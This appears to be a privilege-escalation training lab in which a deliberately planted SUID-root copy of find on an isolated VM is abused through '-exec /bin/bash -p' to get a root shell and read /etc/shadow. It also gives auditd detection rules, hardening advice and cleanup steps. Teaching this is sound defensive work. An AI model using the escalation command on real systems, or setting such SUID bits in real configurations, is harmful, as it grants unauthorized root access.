# Linux SUID to Root

> [!warning] Authorized use only
> Perform this lab **only** against systems you own or are explicitly permitted to test — your own isolated VMs/lab network. Running these techniques against systems without written authorization is illegal. Keep all lab VMs on a host-only / NAT network with no route to production or the internet unless the lab explicitly requires it.

**Module:** 09 · Privilege Escalation · **Difficulty:** Beginner · **Time:** ~30–45 min

## Objective

Deliberately introduce a classic SUID-root misconfiguration on a Linux VM, then — acting as an unprivileged user — enumerate SUID binaries, identify the exploitable one via GTFOBins, and abuse its SUID bit to spawn a root shell. By the end you will understand why the SUID bit on the wrong binary is a full local-root privilege escalation, and how a defender detects and prevents it.

## Prerequisites

- Basic Linux file permissions (the `rwx` bits, ownership, and the special SUID/SGID bits) — see [Finding and Reviewing SUID SGID](../Permissions-in-Linux/Finding-and-Reviewing-SUID-SGID.md).
- Understanding of what the SUID bit does — see [SUID Privilege Escalation](../Permissions-in-Linux/SUID-Privilege-Escalation/SUID-Privilege-Escalation.md).
- A working local shell as a low-privileged user and separate root/sudo access to plant the vulnerable condition.

## Environment / Setup

**Topology:**

| Role | OS / Version | IP (example) | Purpose |
|---|---|---|---|
| Attacker/Target (single box) | Kali Linux (latest) or any Debian/Ubuntu VM | `192.168.56.10` | Self-contained lab: root plants the SUID binary, `lowpriv` exploits it locally |

**Network:** host-only / internal `vboxnet0` — no production route. This lab needs no network at all; escalation is entirely local.

**Tools required:**

| Tool | Purpose | Source |
|---|---|---|
| `find` | Locate SUID binaries on the filesystem | coreutils (pre-installed) |
| `linpeas.sh` | Automated privilege-escalation enumeration | https://github.com/peass-ng/PEASS-ng |
| GTFOBins | Reference for abusing SUID/sudo binaries | https://gtfobins.github.io/ |

**Setup steps (run as root — this creates the deliberate vulnerability):**

```bash
# 1. Create the low-privileged user you will exploit *from*
useradd -m -s /bin/bash lowpriv
echo 'lowpriv:Password123!' | chpasswd

# 2. Plant the vulnerable condition: a SUID-root copy of /usr/bin/find
#    (find is a well-known GTFOBins SUID target)
cp /usr/bin/find /usr/local/bin/find
chown root:root /usr/local/bin/find
chmod 4755 /usr/local/bin/find

# 3. Confirm the SUID bit is set (note the 's' in the owner's execute slot)
ls -l /usr/local/bin/find
```

```text
-rwsr-xr-x 1 root root 320160 Jul 22 14:20 /usr/local/bin/find
```

> [!note] Snapshot first
> Take a VM snapshot now (named `clean`) so you can revert in *Cleanup*. In VirtualBox: `VBoxManage snapshot "<vm-name>" take clean`.

## Walkthrough

> [!note] Guidance
> Switch to the unprivileged user first — everything below is done **as `lowpriv`**, with no sudo rights. This proves the escalation is a real privilege boundary crossing.

### 1. Drop to the low-privileged user and confirm your identity

```bash
su - lowpriv
id
```

```text
uid=1001(lowpriv) gid=1001(lowpriv) groups=1001(lowpriv)
```

You are `uid=1001` with no sudo and no special groups — a genuine unprivileged foothold.

### 2. Enumerate SUID binaries manually

The `-perm -4000` mask matches any file with the SUID bit set; `2>/dev/null` hides the permission-denied noise from directories you cannot read.

```bash
find / -perm -4000 -type f 2>/dev/null
```

```text
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/mount
/usr/bin/su
/usr/bin/umount
/usr/local/bin/find
```

Almost every entry is a normal, expected SUID binary shipped by the distro. The odd one out is `/usr/local/bin/find` — a general-purpose file-search utility living under `/usr/local/bin` with the SUID bit. That is the anomaly to investigate.

### 3. Confirm the anomaly and check GTFOBins

```bash
ls -l /usr/local/bin/find
```

```text
-rwsr-xr-x 1 root root 320160 Jul 22 14:20 /usr/local/bin/find
```

The `s` in the owner-execute slot means the binary runs with the **owner's** privileges (`root`), regardless of who launches it. Checking the [GTFOBins `find` page](https://gtfobins.github.io/gtfobins/find/#suid) shows `find` can execute an arbitrary command via its `-exec` action — and because the process runs as root, that command runs as root too.

### 4. (Optional) Corroborate with linpeas

If you have transferred linpeas to the box (e.g. via a `python3 -m http.server` on the attacker), run it — it flags unexpected SUID binaries automatically.

```bash
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh -q 2>/dev/null | grep -A2 -i suid
```

```text
╔══════════╣ SUID - Check easy privesc, exploits and write perms
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#suid
-rwsr-xr-x 1 root root 320K Jul 22 14:20 /usr/local/bin/find  (Unknown SUID binary!)
```

linpeas highlights `/usr/local/bin/find` in red as an **Unknown SUID binary**, confirming the manual finding.

### 5. Exploit the SUID bit to get a root shell

The GTFOBins technique: use `find`'s `-exec` to launch a shell. The `-p` flag on the resulting shell prevents it from dropping the elevated privileges.

```bash
/usr/local/bin/find . -maxdepth 0 -exec /bin/bash -p \;
```

```text
bash-5.2# id
uid=1001(lowpriv) gid=1001(lowpriv) euid=0(root) groups=1001(lowpriv)
bash-5.2# whoami
root
```

The effective UID is now `0` (root). `bash -p` kept the elevated `euid`, so you have a fully functional root shell.

## Expected Result

> [!success] Proof of success
> Starting as unprivileged `lowpriv` (`uid=1001`), you obtain a shell whose effective UID is `0`. The `whoami` returns `root` and you can now read root-only files such as `/etc/shadow`.

```text
bash-5.2# id
uid=1001(lowpriv) gid=1001(lowpriv) euid=0(root) groups=1001(lowpriv)
bash-5.2# head -n1 /etc/shadow
root:$6$rounds=...:19560:0:99999:7:::
```

## Detection & Blue-Team

> [!note] Guidance
> How a defender sees this attack — the other half of every offensive lab.

- **Telemetry / log sources:** Linux auditd (`SYSCALL`/`EXECVE` records), the `execve` events from a Sysmon-for-Linux / EDR agent, and process-creation logs showing a child shell whose parent is an unexpected SUID binary. A `chmod` audit rule catches the moment the SUID bit is set. Filesystem-integrity tooling (AIDE, Tripwire) records the new file under `/usr/local/bin`.
- **Detection idea:** Alert on any `execve` where the executed binary carries the SUID bit **and** spawns an interactive shell (`/bin/bash`, `/bin/sh`, `/bin/dash`) — especially a binary under a non-standard path like `/usr/local/bin`, `/opt`, `/home`, or `/tmp`. An auditd rule such as `-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k suid_root_shell` flags a non-root login user gaining `euid=0`. Also alert on new SUID files appearing anywhere: `-a always,exit -F arch=b64 -S chmod,fchmod,fchmodat -F auid>=1000 -k suid_change`.
- **Mitigation / hardening:** Do not set the SUID bit on general-purpose utilities (`find`, `vim`, `python`, `bash`, `env`, `nmap`, etc.). Periodically baseline SUID binaries with `find / -perm -4000 -type f 2>/dev/null` and diff against a known-good list. Mount user-writable/data filesystems with `nosuid` (e.g. `/tmp`, `/home`, `/var/tmp`). Remove needless SUID bits with `chmod u-s <file>`. Keep AIDE/Tripwire baselines and alert on any new SUID file.

## Cleanup

- Revert the target VM to the `clean` snapshot, **or** run the teardown below.
- Remove artifacts: the planted SUID binary, the lab user, and any linpeas copy.

```bash
# Run as root
rm -f /usr/local/bin/find        # remove the vulnerable SUID binary
rm -f /tmp/linpeas.sh /tmp/bash  # remove enumeration/exploit artifacts
userdel -r lowpriv               # remove the lab user and its home dir
find / -perm -4000 -type f 2>/dev/null   # verify no rogue SUID binaries remain
```

VirtualBox snapshot revert:

```bash
VBoxManage snapshot "<vm-name>" restore clean
```

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `find ... -exec /bin/bash -p` gives a shell that is still `uid=1001`, `euid=1001` | The binary lost its SUID bit, or you copied it as a non-root owner | As root re-run `chown root:root /usr/local/bin/find && chmod 4755 /usr/local/bin/find`; the owner must be root and the mode must start with `4` |
| Root shell drops back to `lowpriv` immediately | Omitted the `-p` flag; bash resets privileges when `euid != ruid` for a non-`-p` shell | Include `-p`: `-exec /bin/bash -p \;` |
| `/usr/local/bin/find` not listed by the enumeration | Enumerating a different path or the SUID bit is not set | Confirm with `ls -l /usr/local/bin/find`; re-run the `chmod 4755` setup step as root |
| `find` on the SUID copy prints "Permission denied" spam | Normal — you are traversing directories `lowpriv` can't read | Restrict the search with `-maxdepth 0 .` as shown; it does not affect the exploit |
| linpeas won't execute | Not marked executable, or wrong arch | `chmod +x /tmp/linpeas.sh`; ensure you pulled the `linpeas.sh` (not the binary) build |

## References

- GTFOBins — `find` (SUID section): https://gtfobins.github.io/gtfobins/find/#suid
- HackTricks — Linux Privilege Escalation, SUID: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#suid
- PEASS-ng / linpeas: https://github.com/peass-ng/PEASS-ng
- `man 2 setuid`, `man 1 chmod` (the `4000` SUID mode bit)

## Related

- ROADMAP — where this lab fits in the curriculum
- [SUID Privilege Escalation](../Permissions-in-Linux/SUID-Privilege-Escalation/SUID-Privilege-Escalation.md) — the technique this lab practices
- [Finding and Reviewing SUID SGID](../Permissions-in-Linux/Finding-and-Reviewing-SUID-SGID.md) — the discovery/enumeration step behind this lab
